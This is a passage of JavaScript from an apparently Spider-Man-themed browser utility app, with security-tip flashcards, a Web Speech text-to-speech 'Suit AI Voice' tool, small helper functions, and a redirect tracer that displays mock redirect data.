            this.tipStats.categories[tip.category] = (this.tipStats.categories[tip.category] || 0) + 1;
            this.updateTipStats();
        }
    }

    newTip() {
        this.currentTipIndex = Math.floor(Math.random() * this.securityTips.length);
        this.isFlipped = false;
        
        const flashcard = document.getElementById('flashcard');
        const content = document.getElementById('flashcard-content');
        
        content.innerHTML = `
            <h3 style="color: var(--accent-cyan); margin-bottom: 15px;">New Security Tip!</h3>
            <p style="color: var(--text-secondary);">Click the card to reveal today's security knowledge.</p>
        `;
        
        flashcard.style.transform = 'rotateY(0deg)';
    }

    showTipCategory() {
        const categories = [...new Set(this.securityTips.map(tip => tip.category))];
        const categoryList = categories.map(cat => {
            const count = this.securityTips.filter(tip => tip.category === cat).length;
            return `<li style="margin-bottom: 5px;">${cat} (${count} tips)</li>`;
        }).join('');
        
        const modal = document.createElement('div');
        modal.style.cssText = `
            position: fixed; top: 0; left: 0; right: 0; bottom: 0;
            background: rgba(0,0,0,0.8); display: flex; align-items: center; justify-content: center;
            z-index: 1000;
        `;
        
        modal.innerHTML = `
            <div style="background: var(--secondary-bg); border: 2px solid var(--accent-cyan); border-radius: 12px; padding: 30px; max-width: 400px;">
                <h3 style="color: var(--accent-cyan); margin-bottom: 15px;">Security Tip Categories</h3>
                <ul style="color: var(--text-primary); line-height: 1.6;">
                    ${categoryList}
                </ul>
                <button class="btn btn-primary" onclick="this.parentElement.parentElement.remove()" style="margin-top: 20px; width: 100%;">
                    Close
                </button>
            </div>
        `;
        
        document.body.appendChild(modal);
        modal.addEventListener('click', (e) => {
            if (e.target === modal) modal.remove();
        });
    }

    updateTipStats() {
        const statsDiv = document.getElementById('tip-stats');
        const statsContent = document.getElementById('stats-content');
        
        if (this.tipStats.viewed > 0) {
            statsDiv.style.display = 'block';
            
            const categoryStats = Object.entries(this.tipStats.categories)
                .map(([cat, count]) => `<div>${cat}: ${count} tips viewed</div>`)
                .join('');
            
            statsContent.innerHTML = `
                <div style="display: grid; grid-template-columns: 1fr 1fr; gap: 10px;">
                    <div><strong>Total Tips Viewed:</strong> ${this.tipStats.viewed}</div>
                    <div><strong>Categories Explored:</strong> ${Object.keys(this.tipStats.categories).length}</div>
                </div>
                <div style="margin-top: 10px;">
                    <strong>Category Breakdown:</strong>
                    <div style="margin-top: 5px; font-size: 0.9rem;">
                        ${categoryStats}
                    </div>
                </div>
            `;
        }
    }

    loadSuitAI() {
        const title = document.getElementById('tool-title');
        const description = document.getElementById('tool-description');
        const container = document.getElementById('tool-container');
        
        title.textContent = 'Suit AI Voice';
        description.textContent = 'Converts text into a synthesized voice, similar to the onboard AI in a high-tech suit';
        
        container.innerHTML = `
            <div class="tool-content">
                <div class="tool-header">
                    <h3><i class="fas fa-microphone"></i> Suit AI Voice</h3>
                    <p>Text-to-Speech Synthesizer</p>
                </div>
                
                <div class="input-group">
                    <label for="tts-input">Text to Speak:</label>
                    <textarea id="tts-input" placeholder="Enter text for the Suit AI to speak..." rows="4"></textarea>
                </div>
                
                <div class="input-group">
                    <label for="voice-type">Voice Type:</label>
                    <select id="voice-type">
                        <option value="ai-assistant">AI Assistant</option>
                        <option value="spidey-ai">Spidey AI</option>
                        <option value="stark-ai">Stark AI</option>
                        <option value="mission-control">Mission Control</option>
                    </select>
                </div>
                
                <div class="input-group">
                    <label for="speech-rate">Speech Rate:</label>
                    <input type="range" id="speech-rate" min="0.5" max="2" step="0.1" value="1">
                    <span id="rate-value">1.0x</span>
                </div>
                
                <div class="input-group">
                    <label for="speech-pitch">Pitch:</label>
                    <input type="range" id="speech-pitch" min="0.5" max="2" step="0.1" value="1">
                    <span id="pitch-value">1.0x</span>
                </div>
                
                <div style="display: flex; gap: 10px;">
                    <button class="btn btn-primary" onclick="spideyTool.speakText()">
                        <i class="fas fa-play"></i> Speak
                    </button>
                    <button class="btn btn-secondary" onclick="spideyTool.stopSpeaking()">
                        <i class="fas fa-stop"></i> Stop
                    </button>
                </div>
                
                <div class="result-container" id="tts-status" style="display: none;">
                    <h4>Voice Status:</h4>
                    <div class="result-content" id="tts-output"></div>
                </div>
            </div>
        `;
        
        this.initializeTTS();
    }

    initializeTTS() {
        // Setup speech rate slider
        const rateSlider = document.getElementById('speech-rate');
        const rateValue = document.getElementById('rate-value');
        rateSlider.addEventListener('input', () => {
            rateValue.textContent = rateSlider.value + 'x';
        });
        
        // Setup pitch slider
        const pitchSlider = document.getElementById('speech-pitch');
        const pitchValue = document.getElementById('pitch-value');
        pitchSlider.addEventListener('input', () => {
            pitchValue.textContent = pitchSlider.value + 'x';
        });
        
        // Check for speech synthesis support
        if (!('speechSynthesis' in window)) {
            this.showAlert('Speech synthesis is not supported in your browser', 'error');
            document.querySelector('.btn-primary').disabled = true;
        }
    }

    speakText() {
        const text = document.getElementById('tts-input').value;
        const voiceType = document.getElementById('voice-type').value;
        const rate = parseFloat(document.getElementById('speech-rate').value);
        const pitch = parseFloat(document.getElementById('speech-pitch').value);
        
        if (!text.trim()) {
            this.showAlert('Please enter some text to speak', 'warning');
            return;
        }
        
        // Cancel any ongoing speech
        window.speechSynthesis.cancel();
        
        const utterance = new SpeechSynthesisUtterance(text);
        
        // Configure voice based on type
        const voices = window.speechSynthesis.getVoices();
        
        switch(voiceType) {
            case 'ai-assistant':
                utterance.pitch = 1.0;
                utterance.rate = 0.9;
                break;
            case 'spidey-ai':
                utterance.pitch = 1.1;
                utterance.rate = 1.0;
                break;
            case 'stark-ai':
                utterance.pitch = 0.9;
                utterance.rate = 1.1;
                break;
            case 'mission-control':
                utterance.pitch = 0.8;
                utterance.rate = 0.8;
                break;
        }
        
        // Apply user settings
        utterance.rate *= rate;
        utterance.pitch *= pitch;
        
        // Set up event handlers
        utterance.onstart = () => {
            document.getElementById('tts-output').innerHTML = `
                <div style="display: flex; align-items: center; gap: 10px; color: var(--accent-cyan);">
                    <div class="loading"></div>
                    <span>Speaking: "${text.substring(0, 50)}${text.length > 50 ? '...' : ''}"</span>
                </div>
            `;
            document.getElementById('tts-status').style.display = 'block';
        };
        
        utterance.onend = () => {
            document.getElementById('tts-output').innerHTML = `
                <div style="color: #00ff00;">
                    <i class="fas fa-check-circle"></i> Speech completed
                </div>
            `;
        };
        
        utterance.onerror = (event) => {
            document.getElementById('tts-output').innerHTML = `
                <div style="color: var(--accent-red);">
                    <i class="fas fa-exclamation-triangle"></i> Speech error: ${event.error}
                </div>
            `;
        };
        
        // Start speaking
        window.speechSynthesis.speak(utterance);
    }

    stopSpeaking() {
        window.speechSynthesis.cancel();
        document.getElementById('tts-output').innerHTML = `
            <div style="color: var(--accent-yellow);">
                <i class="fas fa-stop"></i> Speech stopped
            </div>
        `;
        document.getElementById('tts-status').style.display = 'block';
    }

    // Utility Functions
    copyToClipboard(text) {
        navigator.clipboard.writeText(text).then(() => {
            this.showAlert('Copied to clipboard!', 'success');
        }).catch(() => {
            // Fallback for older browsers
            const textArea = document.createElement('textarea');
            textArea.value = text;
            document.body.appendChild(textArea);
            textArea.select();
            document.execCommand('copy');
            document.body.removeChild(textArea);
            this.showAlert('Copied to clipboard!', 'success');
        });
    }

    formatFileSize(bytes) {
        if (bytes === 0) return '0 Bytes';
        const k = 1024;
        const sizes = ['Bytes', 'KB', 'MB', 'GB'];
        const i = Math.floor(Math.log(bytes) / Math.log(k));
        return parseFloat((bytes / Math.pow(k, i)).toFixed(2)) + ' ' + sizes[i];
    }

    showAlert(message, type) {
        // Remove existing alerts
        const existingAlert = document.querySelector('.alert');
        if (existingAlert) {
            existingAlert.remove();
        }
        
        const alert = document.createElement('div');
        alert.className = `alert alert-${type}`;
        alert.textContent = message;
        
        const container = document.querySelector('.tool-container');
        container.insertBefore(alert, container.firstChild);
        
        // Auto-remove after 3 seconds
        setTimeout(() => {
            if (alert.parentNode) {
                alert.remove();
            }
        }, 3000);
    }

    downloadProtocol(filename, content) {
        const blob = new Blob([content], { type: 'text/plain' });
        const url = window.URL.createObjectURL(blob);
        const a = document.createElement('a');
        a.href = url;
        a.download = filename + '.txt';
        a.click();
        window.URL.revokeObjectURL(url);
    }
}

// Global function for path tracer
function spideyToolTraceRedirects() {
    const url = document.getElementById('redirect-input').value;
    if (!url.trim()) {
        spideyTool.showAlert('Please enter a URL to trace', 'warning');
        return;
    }

    // Simulate redirect tracing
    const mockRedirects = [
        { url: 'https://bit.ly/example', status: '301', location: 'https://tinyurl.com/redirect1' },
        { url: 'https://tinyurl.com/redirect1', status: '302', location: 'https://medium.com/article' },
        { url: 'https://medium.com/article', status: '200', location: 'Final Destination' }
    ];

    let results = '';
    mockRedirects.forEach((redirect, index) => {
        results += `
            <div style="display: flex; align-items: center; margin-bottom: 15px; padding: 10px; background: rgba(42, 63, 95, 0.3); border-radius: 4px;">
                <div style="margin-right: 15px;">
                    <div style="width: 30px; height: 30px; background: var(--accent-cyan); border-radius: 50%; display: flex; align-items: center; justify-content: center; color: var(--primary-bg); font-weight: bold;">
                        ${index + 1}
                    </div>
                </div>
                <div style="flex: 1;">
                    <div><strong>URL:</strong> <code style="word-break: break-all;">${redirect.url}</code></div>
                    <div><strong>Status:</strong> ${redirect.status}</div>
                    <div><strong>Redirects to:</strong> <code>${redirect.location}</code></div>
                </div>
            </div>
            ${index < mockRedirects.length - 1 ? '<div style="text-align: center; color: var(--accent-cyan); margin: -10px 0;">↓</div>' : ''}
        `;
    });

    document.getElementById('redirect-output').innerHTML = results;
    document.getElementById('redirect-results').style.display = 'block';
}

// Initialize the application
const spideyTool = new SpideyTool();
